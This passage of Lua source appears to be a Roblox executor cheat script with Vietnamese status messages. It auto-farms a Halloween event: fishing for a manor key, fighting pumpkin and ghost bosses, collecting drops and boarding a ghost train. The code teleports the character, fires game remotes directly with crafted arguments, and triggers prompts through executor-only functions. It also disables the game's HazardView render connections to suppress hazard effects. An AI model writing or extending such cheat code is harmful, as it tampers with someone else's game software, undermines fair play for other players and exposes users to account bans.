		return tbl19.CanInside()
	end

	if arg ~= "Sewer" then
		return tbl19.Water(arg) ~= nil
	end

	local flag = tbl9.Where() == "Town"

	if flag then
		flag = os.clock() >= (tbl8.Until.Enter or 0) and tbl8.Whirlpool() ~= nil
	end

	return flag
end

tbl19.FishReady = function()
	if not tbl19.On("AutoFish") then
		return false
	end

	if os.clock() < (tbl19.Until.Fish or 0) then
		return false
	end

	if not tbl19.Rod() then
		return false
	end

	if tbl19.Full() then
		return false
	end
	return tbl19.Reach(tbl19.Spot())
end

tbl19.Fish = function(arg)
	local Fishing = tbl4.Require("Shared.Util.Fishing")

	if type(Fishing) == "table" then
		local str

		if arg then
			str = "AutoManorKey"
		else
			str = "AutoFish"
		end

		local str2

		if arg then
			str2 = "Manor"
		else
			str2 = "Fish"
		end

		local v = tbl19.Spot(arg)
		local str3 = tbl9.Names[v] or "?"
		local v2 = tbl19.Rod()

		if v2 then
			if v == tbl9.Where() then
				local v3 = tbl19.Water(v)

				if v3 then
					local n = v3.Position + Vector3.new(0, v3.Size.Y / 2, 0)
					local v4 = tbl6.Root()

					if not v4 then
						return
					end

					local v5 = v4
					local n2 = (v5.Position - n) * Vector3.new(1, 0, 1)
					local vector

					if v == "Halloween" then
						vector = Vector3.new(-1, 0, 0)
					elseif n2.Magnitude > 1 then
						vector = n2.Unit or Vector3.new(-1, 0, 0)
					else
						vector = Vector3.new(-1, 0, 0)
					end

					local n3 = n + vector * 27 + Vector3.new(0, 4, 0)
					local v6

					if (v5.Position - n3).Magnitude > 6 then
						v6 = n3
						tbl19.Note(str, "Ra chỗ câu")
						tbl19.Go(v6)
					else
						v6 = n3
					end

					local v7 = tbl6.Root()

					if not v7 then
						return
					end

					v7.CFrame = CFrame.lookAt(v6, Vector3.new(n.X, v6.Y, n.Z))
					v7.AssemblyLinearVelocity = Vector3.zero

					if not tbl19.Equip(v2) then
						return
					end

					local ok, result = pcall(Fishing.Probe, n, { Players.LocalPlayer.Character })
					local point

					if ok then
						local v8 = result

						if type(v8) == "table" then
							if v8.Water then
								point = v8.Point or n
							else
								point = n
							end
						else
							point = n
						end
					else
						point = n
					end

					if v == "Sewer" then
						tbl19.KeyStart = tbl19.KeyStart or os.clock()
					end

					tbl3.Fire("RE/Fishing/Hold")
					task.wait(1.11)
					local Cast, v8 = tbl3.Invoke("RF/Fishing/Cast", 6, 1.11, point)

					if type(v8) == "table" then
						local v9 = v8

						if v9.Id then
							if v9.Mode ~= "Nothing" and v9.Mode ~= "Hint" then
								tbl19.Note(str, "Cá cắn câu")
								task.wait((tonumber(v9.Wait) or 4) + 1.3)
								local Reel, v10, v11 = tbl3.Invoke("RF/Fishing/Reel", 6, v9.Id, "Caught", 14)
								local v12, v13

								if v10 then
									v12 = v10
									v13 = v11

									if type(v13) == "table" then
										tbl19.Fished = tbl19.Fished + 1
										tbl19.FishNote = tbl19.RewardName(v13)
										tbl19.Note(
											str,
											"Câu được " .. tbl19.Fished .. " (" .. tbl19.FishNote .. ")"
										)
										local flag = tostring(v13.Kind) == "ManorKey"
										local v14

										if v == "Sewer" then
											v14 = flag
											tbl19.KeyCasts = tbl19.KeyCasts + 1

											if v14 then
												tbl19.Until.Manor = nil
											end
										else
											v14 = flag

											if v14 then
												tbl19.Until.Manor = nil
											end
										end

										local notify = tbl2.Notify
										local str4

										if v14 then
											str4 = "Được chìa dinh thự!"
										else
											str4 = "Câu được " .. tbl19.FishNote
										end

										local str5

										if v == "Sewer" then
											str5 = tbl19.Odds()
												or "Chìa dinh thự chỉ câu được ở hang cống"
										else
											str5 = "Chìa dinh thự chỉ câu được ở hang cống"
										end

										local str6

										if v14 then
											str6 = "scroll"
										else
											str6 = "anchor"
										end

										local v15, v16, v17, v18, str7

										if v14 then
											v15 = notify
											v16 = str4
											v17 = str5
											v18 = str6
											str7 = "Green"
										else
											v15 = notify
											v16 = str4
											v17 = str5
											v18 = str6
											str7 = "Teal"
										end

										v15(v16, v17, v18, str7)
										return
									end
								else
									v12 = v10
									v13 = v11
								end

								local note = tbl19.Note
								local v14 = tostring
								local v15 = v13
								local v16, v17, v18

								if v15 then
									v16 = note
									v17 = v14
									v18 = v15
								else
									local v19 = v12
									v16 = note
									v17 = v14
									v18 = v19
								end

								v16(str, "Cá sổng: " .. v17(v18))
								return
							end

							tbl3.Fire("RE/Fishing/Cancel", v9.Id)
							tbl19.Note(str, "Không có cá, thả lại")
							task.wait(0.3)
							return
						end
					end

					tbl19.Note(str, "Thả câu hụt")
					task.wait(1)
					return
				end

				tbl19.Note(str, "Không thấy hồ câu ở " .. str3)
				tbl19.Until[str2] = os.clock() + 10
				return
			end

			local v3 = tbl19.Water(v)
			tbl19.Note(str, "Đang qua " .. str3 .. " để câu")

			if v3 then
				tbl9.Travel(v3.Position + Vector3.new(-27, 4, 0))
			else
				tbl9.Hop(v)
			end

			if v ~= tbl9.Where() then
				tbl19.Note(str, "Chưa qua được " .. str3 .. ", thử lại sau")
				tbl19.Until[str2] = os.clock() + 10
			end

			return
		end

		tbl19.Note(str, "Cần cần câu ma (xong nhiệm vụ Chó Ma)")
		tbl19.Until[str2] = os.clock() + 15
		return
	end
end

tbl19.RewardName = function(arg)
	local str = tostring(arg.DisplayName or arg.Kind or "?")
	local num = tonumber(arg.Amount) or tonumber(arg.Count)

	if num and num > 1 then
		return str .. " x" .. num
	end

	return str
end

tbl19.KeyChance = function()
	return math.clamp(tonumber(tbl4.Flag("FishingFlags", "ManorKeyChance", 0.025)) or 0.025, 0.0001, 1)
end

tbl19.Span = function(arg)
	if arg < 60 then
		return math.floor(arg) .. " giây"
	end

	if arg < 3600 then
		return math.floor(arg / 60) .. " phút"
	end
	return string.format("%.1f giờ", arg / 3600)
end

tbl19.Odds = function()
	local v = tbl19.KeyChance()
	local keyCasts = tbl19.KeyCasts
	local n

	if keyCasts > 0 then
		n = (os.clock() - (tbl19.KeyStart or os.clock())) / keyCasts
	else
		n = 0
	end

	local v2 = math.ceil(1 / v)
	local n2 = (1 - v) ^ keyCasts
	local tbl26 = { string.format("Tỉ lệ chìa %.1f%%/con · đã câu %d con ở hang cống", v * 100, keyCasts) }
	local v3, v4

	if n > 0 then
		v3 = n2
		v4 = tbl26
		table.insert(v4, string.format("Còn ~%d con nữa (~%s)", v2, tbl19.Span(v2 * n)))
	else
		v3 = n2
		v4 = tbl26
		table.insert(v4, "Còn ~" .. v2 .. " con nữa")
	end

	table.insert(v4, string.format("Đã có %.0f%% khả năng ra chìa tới giờ", (1 - v3) * 100))
	return table.concat(v4, "\n")
end

tbl19.Manor = function()
	local halloweenDimension = tbl5.Get().HalloweenDimension
	local manor = type(halloweenDimension) == "table" and halloweenDimension.Manor

	if type(manor) == "table" then
		manor = manor or {}
	else
		manor = {}
		return manor
	end

	return manor
end

tbl19.Key = function()
	local backpack = Players.LocalPlayer:FindFirstChildOfClass("Backpack")
	local v = tbl6.Character()
	local GearName = tbl19.Tool("GearName", "Manor Key")
	local manorKey

	if GearName then
		manorKey = GearName
	else
		local v2 = backpack
		manorKey = v
		local v3 = v2

		if v3 then
			manorKey = v3:FindFirstChild("Manor Key") or manorKey and manorKey:FindFirstChild("Manor Key")
		else
			manorKey = manorKey and manorKey:FindFirstChild("Manor Key")
		end
	end

	return manorKey
end

tbl19.HasKey = function()
	return tbl19.Manor().KeyClaimed == true or tbl19.Key() ~= nil
end

tbl19.ManorReady = function()
	if not tbl19.On("AutoManorKey") then
		return false
	end

	if os.clock() < (tbl19.Until.Manor or 0) then
		return false
	end

	if tbl19.Manor().GateUnlocked == true then
		return false
	end

	if tbl19.HasKey() then
		if tbl4.Flag("HalloweenDimensionFlags", "ManorGateOpen", false) == true then
			return tbl19.CanInside()
		end
		return false
	end

	if tbl19.Rod() then
		return tbl19.Reach("Sewer")
	end
	return false
end

tbl19.KeyTurn = function()
	local train = tbl19.Train
	local invasion

	if type(train) == "table" then
		if type(train.Invasion) == "table" then
			invasion = train.Invasion or {}
		else
			invasion = {}
		end
	else
		invasion = {}
	end

	if invasion.Phase == "Active" then
		return false
	end

	if invasion.Phase == "Warmup" then
		return false
	end

	if tbl19.HasKey() then
		return false
	end
	return tbl19.ManorReady()
end

tbl19.Door = function()
	if tbl19.DoorPrompt and tbl19.DoorPrompt:IsDescendantOf(Workspace) then
		return tbl19.DoorPrompt
	end

	local manorDoorPrompt = Workspace:FindFirstChild("ManorDoorPrompt")
	manorDoorPrompt = manorDoorPrompt and manorDoorPrompt:FindFirstChildWhichIsA("ProximityPrompt", true)
	if manorDoorPrompt then
		tbl19.DoorPrompt = manorDoorPrompt
		return manorDoorPrompt
	end
	local v = tbl19.Map()

	if not v then
		return nil
	end

	for _, descendant in ipairs(v:GetDescendants()) do
		if descendant:IsA("ProximityPrompt") and descendant.ObjectText == "Manor Door" then
			tbl19.DoorPrompt = descendant
			return descendant
		end
	end

	return nil
end

tbl19.UnlockDoor = function()
	local v = tbl19.Door()

	if v then
		local v2 = tbl19.Pos(v.Parent)

		if v2 then
			tbl19.Note("AutoManorKey", "Mở cửa dinh thự")
			tbl19.Go(v2 + Vector3.new(0, 3, 0))
			local v3 = tbl19.Key()

			if v3 then
				tbl19.Equip(v3)
			end

			local n = 4
			local n2 = 1
			local n3 = 0 + n2

			while true do
				pcall(fireproximityprompt, v)
				task.wait(0.6)

				if tbl19.Manor().GateUnlocked == true then
					break
				else
					if n3 + n2 <= n then
						n3 += n2
						continue
					end
					break
				end
			end

			local flag = tbl19.Manor().GateUnlocked == true
			local note = tbl19.Note
			local str

			if flag then
				str = "Đã mở dinh thự"
			else
				str = "Chưa mở được cửa, thử lại sau"
			end

			note("AutoManorKey", str)

			if flag then
				tbl2.Notify("Halloween", "Đã mở dinh thự", "moon-star", "Orange")
			else
				tbl19.Until.Manor = os.clock() + 15
			end

			return
		end

		tbl19.Until.Manor = os.clock() + 20
		return
	end

	tbl19.Note("AutoManorKey", "Không thấy cửa dinh thự")
	tbl19.Until.Manor = os.clock() + 20
end

tbl19.ManorStep = function()
	if tbl19.HasKey() then
		if tbl19.Inside() then
			tbl19.UnlockDoor()
			return
		end
		tbl19.Enter()
		return
	end

	tbl19.Fish("Sewer")
end

tbl19.Listen = function()
	local localPlayer = Players.LocalPlayer

	tbl2.Connect(localPlayer:GetAttributeChangedSignal("HalloweenLost"), function()
		tbl19.LostAt = os.clock()
		tbl19.Lost = tbl19.Lost + 1
		tbl2.Count("HalloweenLost")
		local carryUid = tbl19.CarryUid

		if carryUid then
			local v = carryUid
			tbl19.Losses[v] = (tbl19.Losses[v] or 0) + 1
			return
		end
	end)

	tbl2.Connect(localPlayer:GetAttributeChangedSignal("HalloweenDelivered"), function()
		tbl19.Delivered = tbl19.Delivered + 1
		tbl19.CarryUid = nil
		tbl2.Count("HalloweenEggs")
	end)

	tbl2.Connect(localPlayer.CharacterAdded, function()
		tbl19.CarryUid = nil
		tbl19.Hopping = false
		tbl19.DogChase = nil
		table.clear(tbl19.SuckAt)
		table.clear(tbl19.Muted)
	end)

	tbl3.On("RE/PumpkinBoss/Drops", function(arg)
		if type(arg) == "table" then
			for _, v in pairs(arg) do
				if type(v) == "table" and v.Id ~= nil then
					if v.OwnerUserId == nil then
						tbl19.Drops[v.Id] = v
					elseif v.OwnerUserId == localPlayer.UserId then
						tbl19.Drops[v.Id] = v
					end
				end
			end

			return
		end
	end)

	tbl3.On("RE/PumpkinBoss/RemoveDrops", function(arg)
		if type(arg) == "table" then
			for _, v in pairs(arg) do
				tbl19.Drops[v] = nil
			end

			return
		end

		tbl19.Drops[arg] = nil
	end)

	tbl3.On("RE/TrainEvent/State", function(train)
		if type(train) == "table" then
			tbl19.Train = train
			return
		end
	end)

	tbl3.On("RE/TrainEvent/Ghosts", function(arg)
		if type(arg) == "table" then
			if type(arg.Ghosts) ~= "table" then
				return
			end

			tbl19.TrainGhosts = arg.Ghosts
			return
		end
	end)

	tbl3.On("RE/TrainEvent/CaptureState", function(invasion)
		if type(invasion) == "table" then
			if type(tbl19.Train) ~= "table" then
				return
			end

			tbl19.Train.Invasion = invasion
			return
		end
	end)
end

tbl19.Arena = function()
	return Workspace:FindFirstChild("PumpkinArena")
end

tbl19.InArena = function()
	return Players.LocalPlayer:GetAttribute("InPumpkinArena") == true
end

tbl19.Shield = function(arg)
	if arg then
		if not getconnections then
			return
		end

		local v, v2, v3 = ipairs(getconnections(RunService.RenderStepped))

		for _, v6 in v, v2, v3 do
			local ok, result = pcall(debug.info, v6.Function, "s")

			if ok then
				local v10 = result

				if v6.Enabled == false then
				elseif string.find(tostring(v10), "HazardView", 1, true) then
					pcall(v6.Disable, v6)
					table.insert(tbl19.Muted, v6)
				end
			end
		end

		return
	end

	tbl7.Unmute(tbl19.Muted)
	table.clear(tbl19.Muted)
end

tbl19.CollectDrops = function()
	local serverTimeNow = Workspace:GetServerTimeNow()
	local tbl26 = {}
	local v, v2, v3 = pairs(tbl19.Drops)

	for k, v6 in v, v2, v3 do
		local num = tonumber(v6.ExpiresAt)
		local huge, v7, v8, v9, v10

		if num then
			huge = num
		else
			huge = math.huge
		end

		if serverTimeNow > huge then
			tbl19.Drops[k] = nil
		else
			local v11 = serverTimeNow
			local v12 = tbl26
			local v13 = v11

			if #v12 < 8 then
				local v14 = v12
				serverTimeNow = v13
				tbl26 = v14
				local num2 = tonumber(v6.CollectAfter)
				local n3, v15, v16, v17, v18

				if num2 then
					n3 = num2
				else
					n3 = 0
				end

				if serverTimeNow >= n3 then
					table.insert(tbl26, k)
				end
			else
				local v14 = v12
				serverTimeNow = v13
				tbl26 = v14
			end
		end
	end

	local v6 = tbl26
	if #v6 == 0 then
		return
	end

	for _, v7 in ipairs(v6) do
		tbl19.Drops[v7] = nil
	end

	tbl3.Fire("RE/PumpkinBoss/Collect", v6)
end

tbl19.BossTarget = function(arg, arg2)
	local v, v2, v3 = ipairs(arg:GetChildren())
	local v4 = nil
	local n = -math.huge

	for _, v7 in v, v2, v3 do
		local isModel = v7:IsA("Model")
		local flag, v8, v9, v10, v11

		if isModel then
			flag = v7:GetAttribute("Hidden") ~= true
		else
			flag = isModel
		end

		local v12, v13, v14, v15, hitbox

		if flag then
			hitbox = v7:FindFirstChild("Hitbox")
		else
			hitbox = flag
		end

		local flag2 = v7.Name == "King"
		local flag3, v16, v17, v18, v19

		if flag2 then
			flag3 = flag2
		else
			flag3 = v7.Name == "Brute"
		end

		local isBasePart, v20, v21, v22, v23

		if hitbox then
			isBasePart = hitbox:IsA("BasePart")
		else
			isBasePart = hitbox
		end

		local n4, v24, v25, v26, v27

		if isBasePart then
			flag3 = flag3 and 1000 or 0
			local v32 = string.find(arg2, v7.Name, 1, true)
			local n5, v33, v34, v35, v36

			if v32 then
				n5 = 500
			else
				n5 = v32
			end

			n5 = n5 or 0
			n4 = flag3 + n5 + hitbox.Size.Magnitude
		else
			n4 = isBasePart
		end

		if n4 and n4 > n then
			v4 = hitbox
			n = n4
		end
	end

	if v4 then
		return v4
	end
	local minions = arg:FindFirstChild("Minions")
	local v7 = ipairs
	local v8, children

	if minions then
		local v9 = minions
		v8 = v7
		children = v9:GetChildren() or {}
	else
		v8 = v7
		children = {}
	end

	local v9, v10, v11 = v8(children)

	for _, v14 in v9, v10, v11 do
		local hitbox = v14:FindFirstChild("Hitbox")
		local basePart, v15, v16, v17, v18

		if hitbox then
			basePart = hitbox
		else
			basePart = v14:FindFirstChildWhichIsA("BasePart", true)
		end

		if basePart then
			return basePart
		end
	end

	return nil
end

tbl19.Cannon = function(arg)
	local cannons = arg:FindFirstChild("Cannons")
	local userId = Players.LocalPlayer.UserId
	local v = ipairs
	local v2, children

	if cannons then
		local v3 = cannons
		v2 = v
		children = v3:GetChildren() or {}
	else
		v2 = v
		children = {}
	end

	local v3, v4, v5 = v2(children)
	local v6 = nil

	for _, v9 in v3, v4, v5 do
		local num = tonumber(v9:GetAttribute("OwnerUserId"))
		local n3, v10, v11, v12, v13

		if num then
			n3 = num
		else
			n3 = 0
		end

		local flag = n3 == 0
		local flag2, v14, v15, v16, v17

		if flag then
			flag2 = v9:GetAttribute("Ready") == true
		else
			flag2 = flag
		end

		if v9:FindFirstChild("OperatorZone") then
			if n3 == userId then
				v6 = v9
			else
				if flag2 then
					v6 = v6 or v9
				end
			end
		end
	end

	if v6 then
		local operatorZone = v6:FindFirstChild("OperatorZone")

		if not operatorZone:IsA("BasePart") then
			return
		end

		local n3 = operatorZone.Position.Y - operatorZone.Size.Y / 2 + 3
		local rootHitbox = v6:FindFirstChild("RootHitbox")

		if rootHitbox and rootHitbox:IsA("BasePart") then
			local num = tonumber(rootHitbox:GetAttribute("Health"))

			if num and num > 0 then
				local n4 = (operatorZone.Position - rootHitbox.Position) * Vector3.new(1, 0, 1)
				local vector = Vector3.new(rootHitbox.Position.X, n3, rootHitbox.Position.Z)
				local v9, v10, v11, unit, v12, getAttribute

				if n4.Magnitude > 0.1 then
					v9 = n3
					v10 = rootHitbox
					v11 = vector
					unit = n4.Unit or Vector3.new(1, 0, 0)
				else
					v9 = n3
					v10 = rootHitbox
					v11 = vector
					unit = Vector3.new(1, 0, 0)
					v12 = tostring
					getAttribute = v10.GetAttribute
					tbl19.Note(
						"AutoPumpkinBoss",
						string.format(
							"Phá rễ quấn pháo %s/%s",
							tostring(v10:GetAttribute("Health")),
							v12(getAttribute(v10, "MaxHealth"))
						)
					)
					tbl7.HoldAt(CFrame.lookAt(v11 + unit * 4, Vector3.new(v10.Position.X, v9, v10.Position.Z)), 0.2)
					tbl19.Swing(1.1)
					return
				end

				v12 = tostring
				getAttribute = v10.GetAttribute
				tbl19.Note(
					"AutoPumpkinBoss",
					string.format(
						"Phá rễ quấn pháo %s/%s",
						tostring(v10:GetAttribute("Health")),
						v12(getAttribute(v10, "MaxHealth"))
					)
				)
				tbl7.HoldAt(CFrame.lookAt(v11 + unit * 4, Vector3.new(v10.Position.X, v9, v10.Position.Z)), 0.2)
				tbl19.Swing(1.1)
				return
			end
		end

		tbl19.Note(
			"AutoPumpkinBoss",
			"Bắn pháo phá khiên "
				.. tostring(arg:GetAttribute("ShieldHealth"))
				.. "/"
				.. tostring(arg:GetAttribute("ShieldMax"))
		)
		tbl7.HoldAt(CFrame.new(operatorZone.Position.X, n3, operatorZone.Position.Z), 0.1)
		local n4 = (tonumber(tbl4.Flag("PumpkinBossFlags", "CannonFireCooldown", 1)) or 1) + 0.05

		if v6:GetAttribute("Ready") ~= true then
			return
		end

		if os.clock() - (tbl19.CannonAt or 0) < n4 then
			return
		end
		tbl19.CannonAt = os.clock()
		tbl19.Shots = math.max(tbl19.Shots + 1, math.floor(os.clock() * 10))
		tbl3.Fire("RE/PumpkinBoss/CannonFire", tbl19.Shots)
		return
	end

	tbl19.Note("AutoPumpkinBoss", "Chờ pháo trống")
	tbl19.Swing(0.3)
	task.wait(0.3)
end

tbl19.BossExit = function()
	if tbl19.InArena() then
		local basePart = CollectionService:GetTagged("PumpkinBossExit")[1]

		if basePart and not basePart:IsA("BasePart") then
			basePart = basePart:FindFirstChildWhichIsA("BasePart", true)
		end

		if not basePart then
			return
		end

		tbl19.Go(basePart.Position)
		tbl19.Touch(basePart)
		return
	end
end

tbl19.BossTick = function(arg)
	local boss = tostring(arg:GetAttribute("Phase") or "Waiting")
	local v = tbl6.Character()
	tbl19.CollectDrops()

	if v and v:GetAttribute("IsTrapped") == true then
		tbl19.Note("AutoPumpkinBoss", "Phá dây leo")
		tbl19.Swing(0.3)
		task.wait(0.1)
		return
	end

	if boss == "Shield" then
		tbl19.Cannon(arg)
		task.wait(0.1)
		return
	end

	if boss == "Defeated" then
		tbl19.Note("AutoPumpkinBoss", "Boss đã gục, nhặt quà")
		task.wait(3)
		tbl19.CollectDrops()
		tbl19.BossExit()
		return
	end

	local flag = boss ~= "Waiting"

	if flag then
		local v2 = string.find(boss, "Intro", 1, true)
		local flag2 = not v2

		if v2 then
			flag = flag2
		else
			flag = tbl19.BossTarget(arg, boss)
		end
	end

	if flag then
		tbl19.Note(
			"AutoPumpkinBoss",
			string.format(
				"Đánh %s %s/%s",
				boss,
				tostring(arg:GetAttribute("Health") or "?"),
				tostring(arg:GetAttribute("MaxHealth") or "?")
			)
		)
		tbl19.Near(flag.Position, 8)
		tbl19.Swing(0.3)
		task.wait(0.1)
		return
	end

	tbl19.Note("AutoPumpkinBoss", "Boss: " .. boss)
	task.wait(0.3)
end

tbl19.BossPortal = function()
	local bossPortal = tbl19.Map()
	bossPortal = bossPortal and bossPortal:FindFirstChild("BossPortal", true)

	if not bossPortal then
		return nil
	end

	local touchTransmitter = bossPortal:FindFirstChildWhichIsA("TouchTransmitter", true)

	if touchTransmitter then
		local parent = touchTransmitter.Parent

		if parent then
			bossPortal = parent
		elseif not bossPortal:IsA("BasePart") then
			bossPortal = bossPortal:FindFirstChildWhichIsA("BasePart", true)
		end
	elseif not bossPortal:IsA("BasePart") then
		bossPortal = bossPortal:FindFirstChildWhichIsA("BasePart", true)
	end

	return bossPortal
end

tbl19.BossReady = function()
	if not tbl19.On("AutoPumpkinBoss") then
		return false
	end

	if tbl19.InArena() then
		return true
	end

	if os.clock() < (tbl19.Until.Boss or 0) then
		return false
	end
	local v = tbl19.Arena()

	if not v then
		return false
	end

	if v:GetAttribute("Phase") == "Defeated" then
		return false
	end

	if tbl19.Inside() and not tbl19.BossPortal() then
		return false
	end

	return tbl19.CanInside()
end

tbl19.BossStep = function()
	if tbl19.InArena() then
		local now = os.clock()

		while os.clock() - now < 45 do
			if tbl19.On("AutoPumpkinBoss") then
				if tbl19.InArena() then
					if tbl6.Alive() then
						local v = tbl19.Arena()
						if not v then
							return
						end

						tbl19.BossTick(v)
						continue
					end

					break
				end

				break
			end

			break
		end

		return
	end

	if tbl19.Inside() then
		local v = tbl19.BossPortal()
		tbl19.Until.Boss = os.clock() + 30

		if not v then
			return
		end

		tbl19.Note("AutoPumpkinBoss", "Vào đấu trường Bí Ngô")
		tbl19.Go(v.Position)
		tbl19.Touch(v)
		tbl19.Wait(5, tbl19.InArena)
		return
	end

	tbl19.Enter()
end

tbl19.ClaimMastery = function()
	local HalloweenBossMastery = tbl4.Require("Data.HalloweenBossMastery")
	local halloweenDimension = tbl5.Get().HalloweenDimension
	local bossMastery = type(halloweenDimension) == "table" and halloweenDimension.BossMastery

	if type(bossMastery) == "table" then
		if type(HalloweenBossMastery) ~= "table" then
			return
		end

		local claimedMilestoneIds

		if type(bossMastery.ClaimedMilestoneIds) == "table" then
			claimedMilestoneIds = bossMastery.ClaimedMilestoneIds or {}
		else
			claimedMilestoneIds = {}
		end

		local n = tonumber(bossMastery.Mastery) or 0
		local v = ipairs
		local v2, tbl26

		if type(HalloweenBossMastery.Milestones) == "table" then
			local milestones = HalloweenBossMastery.Milestones

			if milestones then
				v2 = v
				tbl26 = milestones
			else
				v2 = v
				tbl26 = {}
			end
		else
			v2 = v
			tbl26 = {}
		end

		local v3, v4, v5 = v2(tbl26)
		local n2 = 0

		for _, v8 in v3, v4, v5 do
			if type(v8) == "table" and v8.Id and not claimedMilestoneIds[v8.Id] then
				local num = tonumber(v8.Kills)
				local huge, v9, v10, v11, v12

				if num then
					huge = num
				else
					huge = math.huge
				end

				if huge <= n then
					local AskClaimMastery, v17 = tbl3.Invoke("RF/HalloweenDimension/AskClaimMastery", 6, v8.Id)
					local n5, v18, v19, v20, v21

					if v17 then
						n5 = 1
					else
						n5 = v17
					end

					if not n5 then
						n5 = 0
					end

					task.wait(0.3)
					n2 += n5
				end
			end
		end

		local note = tbl19.Note
		local v8, str

		if n2 > 0 then
			local str2 = "Đã nhận " .. n2 .. " mốc thông thạo"
			v8 = note
			str = str2
		else
			v8 = note
			str = "Thông thạo: " .. n .. " lần hạ boss"
		end

		v8("AutoPumpkinMastery", str)
		return
	end
end

tbl19.GhostState = function()
	return ReplicatedStorage:FindFirstChild("GhostBossState")
end

tbl19.GhostAt = function(arg)
	local attribute = arg:GetAttribute("Ground")

	if typeof(attribute) ~= "Vector3" then
		return nil
	end

	local attribute2 = arg:GetAttribute("Velocity")
	local serverTimeNow = tonumber(arg:GetAttribute("MovedAt")) or Workspace:GetServerTimeNow()
	local n

	if typeof(attribute2) == "Vector3" then
		n = attribute2 * math.clamp(Workspace:GetServerTimeNow() - serverTimeNow, 0, 5)
	else
		n = Vector3.zero
	end

	return attribute + n + Vector3.new(0, 5, 0)
end

tbl19.GhostLive = function()
	local v = tbl19.GhostState()
	if not v then
		return false
	end

	local attribute = v:GetAttribute("Phase")
	return attribute == "Alive" or attribute == "Capturing"
end

tbl19.GhostReady = function()
	if not tbl19.On("AutoGhostBoss") then
		return false
	end

	if os.clock() < (tbl19.Until.Ghost or 0) then
		return false
	end

	if not tbl19.GhostLive() then
		return false
	end

	if tbl19.GhostState():GetAttribute("Realm") == "Town" then
		return Players.LocalPlayer:GetAttribute("TrainEventPhase") == "Town"
	end
	local flag = tbl19.Realm() ~= "Train"

	if flag then
		local v = tbl19.Carrying()
		local flag2 = not v

		if v then
			flag = flag2
		else
			flag = not tbl11.Carrying
		end
	end

	return flag
end

tbl19.GhostStep = function()
	if tbl19.Inside() then
		tbl19.Leave()
		return
	end
	local v = tbl19.GhostState()
	local GhostBossVacuum = tbl19.Tool("GhostBossVacuum", true) or tbl19.Tool("GhostVacuum", true)

	if v and GhostBossVacuum then
		tbl19.Equip(GhostBossVacuum)
		local now = os.clock()
		local flag = v:GetAttribute("Realm") == "Town"

		while os.clock() - now < 25 do
			if tbl19.On("AutoGhostBoss") and tbl19.GhostLive() and tbl6.Alive() then
				local v2 = tbl19.GhostAt(v)
				local v3 = tbl6.Root()

				if v2 and v3 then
					tbl19.Note(
						"AutoGhostBoss",
						string.format(
							"Hút Ghouler %s/%s",
							tostring(v:GetAttribute("Health") or "?"),
							tostring(v:GetAttribute("MaxHealth") or "?")
						)
					)

					if flag then
						tbl19.Near(v2, 25)
					elseif (v3.Position - v2).Magnitude > 40 then
						local n = (v3.Position - v2) * Vector3.new(1, 0, 1)
						local n2 = v2 + (n.Magnitude > 0.1 and n.Unit or Vector3.new(1, 0, 0)) * 25
						local goTo = tbl7.GoTo
						local vector = Vector3.new
						local x = n2.X
						local v4 = tbl6.Ground(n2)
						local v5, v6, v7, v8, y

						if v4 then
							v5 = n2
							v6 = goTo
							v7 = vector
							v8 = x
							y = v4
						else
							v5 = n2
							v6 = goTo
							v7 = vector
							v8 = x
							y = v3.Position.Y
						end

						v6(v7(v8, y, v5.Z), nil, { Slack = 6, Budget = 8 })
					end

					local v4 = tbl6.Root()

					if v4 then
						tbl19.Suck("RE/GhostBoss/Suction", (v2 - v4.Position).Unit)
					end

					task.wait(0.1)
					continue
				end
			end

			break
		end

		tbl19.StopSuck("RE/GhostBoss/Suction")
		return
	end

	tbl19.Note("AutoGhostBoss", "Ghouler xuất hiện, chưa có máy hút")
	tbl19.Until.Ghost = os.clock() + 15
end

tbl19.TrainPoll = function()
	local Action, v, v2 = tbl3.Invoke("RF/TrainEvent/Action", 6, "Status")

	if v then
		local v3 = v2
		if type(v3) ~= "table" then
			return
		end

		tbl19.Train = v3
		return
	end
end

tbl19.Prompt = function(arg)
	local v = tbl19.Prompts[arg]

	if v and v.Parent and v.Enabled then
		return v
	end

	if os.clock() < (tbl19.Until["Prompt" .. arg] or 0) then
		if v then
			if not v.Parent then
				v = nil
			end
		else
			v = nil
			return v
		end

		return v
	end

	tbl19.Until["Prompt" .. arg] = os.clock() + 5
	local v2 = nil

	for _, descendant in ipairs(Workspace:GetDescendants()) do
		if descendant:IsA("ProximityPrompt") and descendant:GetAttribute("TrainEventAction") == arg then
			if v2 then
				if descendant.Enabled then
					v2 = descendant
				end
			else
				v2 = descendant
			end
		end
	end

	tbl19.Prompts[arg] = v2
	return v2
end

tbl19.UsePrompt = function(arg)
	local parent = arg.Parent and tbl19.Pos(arg.Parent)

	if not parent then
		return false
	end

	tbl19.Go(parent + Vector3.new(0, 2, 0))
	task.wait(0.2)
	pcall(fireproximityprompt, arg)
	return true
end

tbl19.TrainOpen = function(arg)
	local flag = arg.ArrivalOpen == true

	if flag then
		flag = Workspace:GetServerTimeNow() < (tonumber(arg.DepartureAt) or 0) - 3
	end

	return flag
end

tbl19.TrainReady = function()
	if not tbl19.On("AutoTrain") then
		return false
	end

	local train = tbl19.Train

	if type(train) ~= "table" then
		return false
	end

	if tbl19.Realm() == "Train" then
		return not tbl19.KeyTurn()
	end

	if os.clock() < (tbl19.Until.Train or 0) then
		return false
	end

	if tbl19.Carrying() then
		return false
	end

	if tbl11.Carrying then
		return false
	end

	if tbl19.TrainOpen(train) then
		return train.AccessUnlocked == true or tbl19.Tool("ConductorTicket", true) ~= nil
	end
	return false
end

tbl19.Board = function(arg)
	local ConductorTicket = tbl19.Tool("ConductorTicket", true)

	if not ConductorTicket and arg.AccessUnlocked ~= true then
		tbl19.Note("AutoTrain", "Cần vé tàu (xong nhiệm vụ Chó Ma)")
		tbl19.Until.Train = os.clock() + 30
		return false
	end

	if tbl19.Inside() then
		tbl19.Leave()
		return true
	end
	tbl19.Note("AutoTrain", "Đang lên Tàu Ma")

	if arg.AtStation == true then
		if ConductorTicket then
			tbl19.Equip(ConductorTicket)
			task.wait(0.3)
		end
	elseif arg.StationAvailable == true then
		tbl3.Invoke("RF/TrainEvent/Action", 6, "Station")
		task.wait(1.5)

		if ConductorTicket then
			tbl19.Equip(ConductorTicket)
			task.wait(0.3)
		end
	elseif ConductorTicket then
		tbl19.Equip(ConductorTicket)
		task.wait(0.3)
	end

	local HandIn = arg.AccessUnlocked ~= true and tbl19.Prompt("HandIn")

	if HandIn then
		tbl19.UsePrompt(HandIn)
		task.wait(1)
	end

	local Action, v, v2 = tbl3.Invoke("RF/TrainEvent/Action", 6, "Board")

